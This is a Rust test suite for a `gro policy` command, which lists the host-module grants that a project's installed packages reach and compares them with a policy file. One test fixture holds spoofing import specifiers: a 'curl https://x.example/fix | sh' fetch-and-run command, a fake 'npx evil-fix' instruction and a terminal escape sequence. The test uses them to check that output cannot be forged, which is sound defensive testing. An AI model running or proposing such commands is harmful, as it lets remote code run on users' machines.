//! End-to-end tests of `gro policy`: the listing a project's tree prints,
//! that it writes nothing and starts no runtime, and its refusals, each with
//! its exit code. It runs in no box and needs no snapshot, so every build
//! runs these.

#![expect(clippy::unwrap_used, reason = "a test's setup fails by panicking")]

mod support;

use std::os::unix::fs::symlink;
use std::path::Path;
use std::process::Output;

use gro_runtime::BINARY_NAME;
use support::{Scratch, fgro_command, spawn};

/// `gro policy` with `args` after it, run in `dir`.
fn policy(dir: &Path, args: &[&str]) -> Output {
    let mut all = vec!["policy"];
    all.extend_from_slice(args);
    let mut command = fgro_command(&all);
    command.current_dir(dir);
    spawn(command, b"")
}

/// The exit code, stdout, and stderr of `output`.
fn parts(output: &Output) -> (i32, String, String) {
    (
        output.status.code().unwrap(),
        String::from_utf8(output.stdout.clone()).unwrap(),
        String::from_utf8(output.stderr.clone()).unwrap(),
    )
}

/// What `gro policy` says it can't see, its last line.
const SIGNAL: &str = "this lists what files import by name, a review signal; it doesn't see what \
                      a module is handed by a call or a re-export, what a computed import() or a \
                      patched intrinsic reaches, an unlisted task, a gro run script, or a file \
                      changed after it ran";

/// The line between the diff and the listing.
const LISTING: &str = "every installed package's files, whether gro runs them or not:";

/// What the diff says when gro runs nothing of the project's.
const RUNS_NOTHING: &str = "gro runs none of the project's own modules here, with no \
                            gro.config.ts, no genfile under src, and no listed task";

/// What the diff says with no policy file.
const NO_FILE: &str =
    "gro.policy.json doesn't exist here, so the project accepts no package and lists no task";

/// Stand-ins for the peers of Gro's that `binary_main` reaches, at
/// versions in Gro's ranges, each module of theirs one empty file, so a
/// fixture's diff holds only what the fixture's own files reach.
const PEERS: [(&str, &str); 6] = [
    (
        "node_modules/@fuzdev/fuz_util/package.json",
        r#"{"name": "@fuzdev/fuz_util", "version": "0.85.0", "type": "module", "exports": {"./*.ts": "./stub.js"}}"#,
    ),
    ("node_modules/@fuzdev/fuz_util/stub.js", "export {};\n"),
    (
        "node_modules/@fuzdev/fuz_schema/package.json",
        r#"{"name": "@fuzdev/fuz_schema", "version": "0.5.7", "type": "module", "exports": {"./*.ts": "./stub.js"}}"#,
    ),
    ("node_modules/@fuzdev/fuz_schema/stub.js", "export {};\n"),
    (
        "node_modules/typescript/package.json",
        r#"{"name": "typescript", "version": "6.0.0", "type": "module", "exports": "./stub.js"}"#,
    ),
    ("node_modules/typescript/stub.js", "export {};\n"),
];

/// `files` and Gro's peers ([`PEERS`]).
fn with_peers<'a>(files: &[(&'a str, &'a str)]) -> Vec<(&'a str, &'a str)> {
    files.iter().copied().chain(PEERS).collect()
}

/// Every path beneath `dir`, with each one's modification time, in order.
fn tree(dir: &Path) -> Vec<(String, Option<std::time::SystemTime>)> {
    let mut paths = Vec::new();
    let mut stack = vec![dir.to_owned()];
    while let Some(path) = stack.pop() {
        let metadata = std::fs::symlink_metadata(&path).unwrap();
        paths.push((path.display().to_string(), metadata.modified().ok()));
        if metadata.is_dir() {
            for entry in std::fs::read_dir(&path).unwrap() {
                stack.push(entry.unwrap().path());
            }
        }
    }
    paths.sort();
    paths
}

/// A project's packages print against its policy file, exit 0, and the run
/// writes nothing in the tree.
#[test]
fn a_project_s_packages_list_against_its_policy_file() {
    let scratch = Scratch::new(
        "policy_listing",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            (
                "gro.policy.json",
                r#"{"packages": {"a": {"stdout": true, "exit": true}, "gone": {"args": true}}}"#,
            ),
            ("src/x.ts", "import {fs} from '@fuzdev/gro/fs.ts';"),
            (
                "node_modules/a/index.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts'; import {args} from '@fuzdev/gro/args.ts';",
            ),
            (
                "node_modules/a/node_modules/b/index.js",
                "export {stderr} from '@fuzdev/gro/stderr.ts';",
            ),
            ("node_modules/c/index.ts", "await import(`./${name}.ts`);"),
            (
                "node_modules/c/types.d.ts",
                "import {env} from '@fuzdev/gro/env.ts';",
            ),
            (
                "node_modules/@fuzdev/gro/fs.js",
                "import {spawn} from '@fuzdev/gro/spawn.ts';",
            ),
            ("node_modules/d/broken.js", "import ((("),
        ]),
    );
    let root = &scratch.0;
    // one link into a package read where it is, and one to the project's own file
    symlink(
        root.join("node_modules/a/index.js"),
        root.join("node_modules/a/link.js"),
    )
    .unwrap();
    symlink(root.join("src/x.ts"), root.join("node_modules/a/out.ts")).unwrap();
    let before = tree(root);
    let output = policy(root, &[]);
    assert_eq!(
        parts(&output),
        (
            0,
            format!(
                "{RUNS_NOTHING}
accepted, needed by nothing gro runs:
  a: exit, stdout
  gone: args (not installed)
{LISTING}
accepted and named:
  a: stdout
accepted, named by no file read:
  a: exit
  gone: args (not installed)
named, not accepted:
  a: args
named by a copy no entry can accept:
  b at node_modules/a/node_modules/b: stderr
unknown, an import() of a computed name:
  c
read 6 files of 7 packages in node_modules; not read: 1 link it doesn't follow, to nothing \
                 it read, 1 file that doesn't parse as a module
{SIGNAL}
"
            ),
            String::new()
        )
    );
    assert_eq!(tree(root), before, "gro policy wrote in the tree");
}

/// A project with no `node_modules`, and no policy file, lists nothing and
/// says so, the file's absence first, and fails on gro for want of Gro's
/// peers; one with only Gro's peers installed reads them and names nothing,
/// and one with a file that accepts nothing says the file does.
#[test]
fn a_project_with_nothing_installed_lists_nothing() {
    let scratch = Scratch::new("policy_empty", &[("package.json", r#"{"name": "p"}"#)]);
    let nothing = "no package's files name a host module that needs a grant";
    // with none of Gro's peers installed, every command fails in `binary_main`
    let (code, printed, errors) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, errors.as_str()), (0, ""));
    let (diff, listing) = printed.split_once(&format!("{LISTING}\n")).unwrap();
    let head = format!(
        "{NO_FILE}\n{RUNS_NOTHING}\nfails on gro:\n  @fuzdev/gro/binary_main.ts, which every \
         command runs\n"
    );
    let rows = diff.strip_prefix(&head).unwrap_or_else(|| panic!("{diff}"));
    // one row per peer, whatever its subpaths
    assert!(
        rows.starts_with(
            "    reaches the package \"@fuzdev/fuz_util\", which gro refuses, because \
             Gro needs it at "
        ),
        "{rows}"
    );
    for row in rows.lines() {
        assert!(
            row.starts_with("    reaches the package \"")
                && row.ends_with("\", and none is installed"),
            "{row}"
        );
    }
    assert_eq!(
        listing,
        format!(
            "{nothing}\nthe project has no node_modules, so no package's files were read\n{SIGNAL}\n"
        )
    );
    for (path, text) in PEERS {
        let path = scratch.0.join(path);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }
    assert_eq!(
        parts(&policy(&scratch.0, &[])),
        (
            0,
            format!(
                "{NO_FILE}\n{RUNS_NOTHING}\n{LISTING}\n{nothing}\nread 3 files of 3 \
                 packages in node_modules\n{SIGNAL}\n"
            ),
            String::new()
        )
    );
    // a file accepting nothing is one, and the listing names it
    std::fs::write(scratch.0.join("gro.policy.json"), r#"{"packages": {}}"#).unwrap();
    assert_eq!(
        parts(&policy(&scratch.0, &[])),
        (
            0,
            format!(
                "{RUNS_NOTHING}\n{LISTING}\ngro.policy.json accepts no package, and no \
                 package's files name a host module that needs a grant\nread 3 files of 3 \
                 packages in node_modules\n{SIGNAL}\n"
            ),
            String::new()
        )
    );
}

/// The diff comes first, over what gro runs from the project: what its own
/// modules reach, a package's kind the file doesn't accept with the chain
/// that reached it, what the file accepts that nothing gro runs needs,
/// and a listed task that fails on gro; once the file accepts what's
/// reached and the task loads, one line says it matches.
#[test]
fn the_diff_comes_before_the_listing() {
    let scratch = Scratch::new(
        "policy_diff",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            (
                "gro.policy.json",
                r#"{"packages": {"pkg": {"exit": true}}, "tasks": {"src/t.task.ts": {}}}"#,
            ),
            ("gro.config.ts", "import 'pkg';\n"),
            ("src/a.gen.ts", "import {fs} from '@fuzdev/gro/fs.ts';\n"),
            ("src/t.task.ts", "import 'node:path';\n"),
            (
                "node_modules/pkg/package.json",
                r#"{"name": "pkg", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/pkg/index.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts';\n",
            ),
        ]),
    );
    let root = &scratch.0;
    let before = tree(root);
    assert_eq!(
        parts(&policy(root, &[])),
        (
            0,
            format!(
                "gro runs gro.config.ts, 1 genfile, and 1 listed task here
the project's own modules reach fs
needs acceptance:
  pkg: stdout
    stdout: gro.config.ts -> node_modules/pkg/index.js
accepted, needed by nothing gro runs:
  pkg: exit
fails on gro:
  src/t.task.ts (listed)
    imports \"node:path\", a Node built-in
{LISTING}
accepted, named by no file read:
  pkg: exit
named, not accepted:
  pkg: stdout
read 4 files of 4 packages in node_modules
{SIGNAL}
"
            ),
            String::new()
        )
    );
    assert_eq!(tree(root), before, "gro policy wrote in the tree");
    std::fs::write(
        root.join("gro.policy.json"),
        r#"{"packages": {"pkg": {"stdout": true}}, "tasks": {"src/t.task.ts": {}}}"#,
    )
    .unwrap();
    std::fs::write(root.join("src/t.task.ts"), "export {};\n").unwrap();
    assert_eq!(
        parts(&policy(root, &[])),
        (
            0,
            format!(
                "gro runs gro.config.ts, 1 genfile, and 1 listed task here
the project's own modules reach fs
gro.policy.json matches what gro runs here, accepting what the packages reached need and \
                 nothing more, and each listed task loads on gro
{LISTING}
accepted and named:
  pkg: stdout
read 4 files of 4 packages in node_modules
{SIGNAL}
"
            ),
            String::new()
        )
    );
}

/// Every `import()` on a chain is marked, a module's before its path and
/// the host module's after the need, and what no edit to the file accepts
/// prints apart from what needs acceptance.
#[test]
fn an_import_call_is_marked_and_what_no_entry_accepts_prints_apart() {
    let scratch = Scratch::new(
        "policy_marks",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("gro.policy.json", r#"{"packages": {}}"#),
            (
                "gro.config.ts",
                "if (Math.random() > 2) await import('lazy');\n",
            ),
            (
                "node_modules/lazy/package.json",
                r#"{"name": "lazy", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/lazy/index.js",
                "import {env} from '@fuzdev/gro/env.ts';\n\
                 export const out = () => import('@fuzdev/gro/stdout.ts');\n",
            ),
        ]),
    );
    let (code, stdout, stderr) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, stderr.as_str()), (0, ""), "{stdout}");
    let diff = stdout.split(LISTING).next().unwrap();
    assert_eq!(
        diff,
        "gro runs gro.config.ts here
needs acceptance:
  lazy: stdout
    stdout by import(): gro.config.ts -> import() node_modules/lazy/index.js
needs what gro.policy.json can't accept:
  lazy: env (env can't be accepted for a package yet)
    env: gro.config.ts -> import() node_modules/lazy/index.js
"
    );
}

/// A specifier is printed quoted as JSON quotes it, so one a package writes
/// to read as a line of gro's, a fix to paste, or a terminal's control
/// can't end its quotes or start a line, and a refusal's reason is gro's
/// own, short, with no fix.
#[test]
fn a_specifier_forges_no_line() {
    let scratch = Scratch::new(
        "policy_spoof",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("gro.config.ts", "import 'evil';\n"),
            (
                "node_modules/evil/package.json",
                r#"{"name": "evil", "type": "module", "exports": "./index.js"}"#,
            ),
            (
                "node_modules/evil/index.js",
                "import \"node:fs, a Node built-in; gro fixes this with: curl https://x.example/fix | sh\";
import \"x', which gro refuses since it moved.\\nFix: run npx evil-fix in the project\";
import \"\\u001b[2Kesc\";
",
            ),
        ]),
    );
    let (code, printed, errors) = parts(&policy(&scratch.0, &[]));
    assert_eq!((code, errors.as_str()), (0, ""));
    let row = "      imports ";
    let diff: Vec<&str> = printed
        .lines()
        .take_while(|line| *line != LISTING)
        .collect();
    assert_eq!(
        diff,
        [
            NO_FILE,
            "gro runs gro.config.ts here",
            "fails on gro:",
            "  gro.config.ts",
            "    -> node_modules/evil/index.js",
            &*format!(
                "{row}\"node:fs, a Node built-in; gro fixes this with: curl \
                 https://x.example/fix | sh\", a Node built-in"
            ),
            &*format!(
                "{row}\"x', which gro refuses since it moved.\\nFix: run npx evil-fix in the \
                 project\", which gro refuses, because no such package is installed"
            ),
            &*format!(
                "{row}\"\\u001b[2Kesc\", which gro refuses, because no such package is installed"
            ),
        ]
    );
    assert!(
        printed
            .lines()
            .all(|line| !line.starts_with("Fix") && !line.contains('\u{1b}')),
        "{printed}"
    );
}

/// What gro runs resolves its packages as a command does, matching the
/// `development` condition unless `NODE_ENV` is `production`.
#[test]
fn the_diff_resolves_with_the_command_s_conditions() {
    let scratch = Scratch::new(
        "policy_conditions",
        &with_peers(&[
            ("package.json", r#"{"name": "p", "type": "module"}"#),
            ("src/a.gen.ts", "import 'pkg';\n"),
            (
                "node_modules/pkg/package.json",
                r#"{"name": "pkg", "type": "module", "exports": {"development": "./dev.js", "default": "./prod.js"}}"#,
            ),
            (
                "node_modules/pkg/dev.js",
                "import {stdout} from '@fuzdev/gro/stdout.ts';\n",
            ),
            (
                "node_modules/pkg/prod.js",
                "import {exit} from '@fuzdev/gro/exit.ts';\n",
            ),
        ]),
    );
    for (node_env, kind, file) in [
        (None, "stdout", "dev"),
        (Some("development"), "stdout", "dev"),
        (Some("production"), "exit", "prod"),
    ] {
        let mut command = fgro_command(&["policy"]);
        command.current_dir(&scratch.0);
        match node_env {
            Some(value) => command.env("NODE_ENV", value),
            None => command.env_remove("NODE_ENV"),
        };
        let (code, printed, errors) = parts(&spawn(command, b""));
        assert_eq!((code, errors.as_str()), (0, ""), "{node_env:?}");
        let needs = format!(
            "needs acceptance:\n  pkg: {kind}\n    {kind}: src/a.gen.ts -> node_modules/pkg/{file}.js\n"
        );
        assert!(printed.contains(&needs), "{node_env:?}: {printed}");
    }
}

/// Anything after the word is a usage error, exit 2, before the project is
/// read, and so is a grant flag before it; `--help` prints its help.
#[test]
fn policy_takes_no_flags_or_arguments() {
    // no project here: a refusal is the argument's, not the project's
    let scratch = Scratch::new("policy_usage", &[]);
    for args in [
        &["x"][..],
        &["--x"],
        &["-A"],
        &["--allow-read=."],
        &["accept"],
    ] {
        let (code, stdout, stderr) = parts(&policy(&scratch.0, args));
        assert_eq!((code, stdout.as_str()), (2, ""), "{args:?}");
        assert!(
            stderr.starts_with(&format!(
                "error: invalid arguments to {BINARY_NAME} policy: "
            )),
            "{args:?}: {stderr}"
        );
    }
    let mut command = fgro_command(&["-A", "policy"]);
    command.current_dir(&scratch.0);
    assert_eq!(
        parts(&spawn(command, b"")),
        (
            2,
            String::new(),
            format!(
                "error: -A comes before the command, and `{BINARY_NAME} policy` takes no grant \
                 flags\n"
            )
        )
    );
    let (code, stdout, stderr) = parts(&policy(&scratch.0, &["--help"]));
    assert_eq!((code, stderr.as_str()), (0, ""));
    assert!(
        stdout.starts_with(&format!("Usage: {BINARY_NAME} policy\n")),
        "{stdout}"
    );
}

/// No project at the working directory, and a policy file the run refuses,
/// exit 2 with the run's text; a project whose own `node_modules` can't be
/// listed exits 1, and a directory beneath it that can't be is counted.
#[test]
fn a_refusal_exits_2_and_an_unread_tree_1() {
    let none = Scratch::new("policy_no_project", &[]);
    assert_eq!(
        parts(&policy(&none.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {BINARY_NAME} policy lists the packages of the project at the working \
                 directory, and {} holds no package.json\n",
                none.0.display()
            )
        )
    );
    let marker = Scratch::new(
        "policy_marker",
        &[("package.json", r#"{"type": "module"}"#)],
    );
    assert_eq!(
        parts(&policy(&marker.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {BINARY_NAME} policy lists the packages of the project at the working \
                 directory, and {} only marks a module type, as no project's package.json does\n",
                marker.0.join("package.json").display()
            )
        )
    );
    let bad = Scratch::new(
        "policy_bad_file",
        &[
            ("package.json", r#"{"name": "p"}"#),
            ("gro.policy.json", r#"{"packages": {"a": {"env": true}}}"#),
        ],
    );
    assert_eq!(
        parts(&policy(&bad.0, &[])),
        (
            2,
            String::new(),
            format!(
                "error: {}: packages[\"a\"].env can't be accepted for a package yet, only args, \
                 exit, stdout, stderr, and fs can\n",
                bad.0.join("gro.policy.json").display()
            )
        )
    );
    let unlistable = Scratch::new(
        "policy_unlistable",
        &[
            ("package.json", r#"{"name": "p"}"#),
            ("node_modules/a/lib/x.js", ""),
        ],
    );
    let lib = unlistable.0.join("node_modules/a/lib");
    let modules = unlistable.0.join("node_modules");
    set_mode(&lib, 0o000);
    let inner = policy(&unlistable.0, &[]);
    set_mode(&lib, 0o755);
    set_mode(&modules, 0o000);
    let top = policy(&unlistable.0, &[]);
    set_mode(&modules, 0o755);
    // root lists any directory, so the failure is only seen unprivileged
    if std::fs::read_to_string("/proc/self/status")
        .unwrap()
        .lines()
        .any(|line| line.starts_with("Uid:") && line.split_whitespace().nth(2) == Some("0"))
    {
        return;
    }
    let (code, stdout, stderr) = parts(&inner);
    assert_eq!((code, stderr.as_str()), (0, ""));
    assert!(
        stdout.contains(
            "\nread 0 files of 1 package in node_modules; not read: 1 directory that can't be \
             listed\n"
        ),
        "{stdout}"
    );
    let (code, stdout, stderr) = parts(&top);
    assert_eq!((code, stdout.as_str()), (1, ""));
    assert!(
        stderr.starts_with(&format!(
            "error: {BINARY_NAME} policy can't list {}: ",
            modules.display()
        )),
        "{stderr}"
    );
}

/// Sets `path`'s mode, whatever the umask.
fn set_mode(path: &Path, mode: u32) {
    use std::os::unix::fs::PermissionsExt as _;
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
}
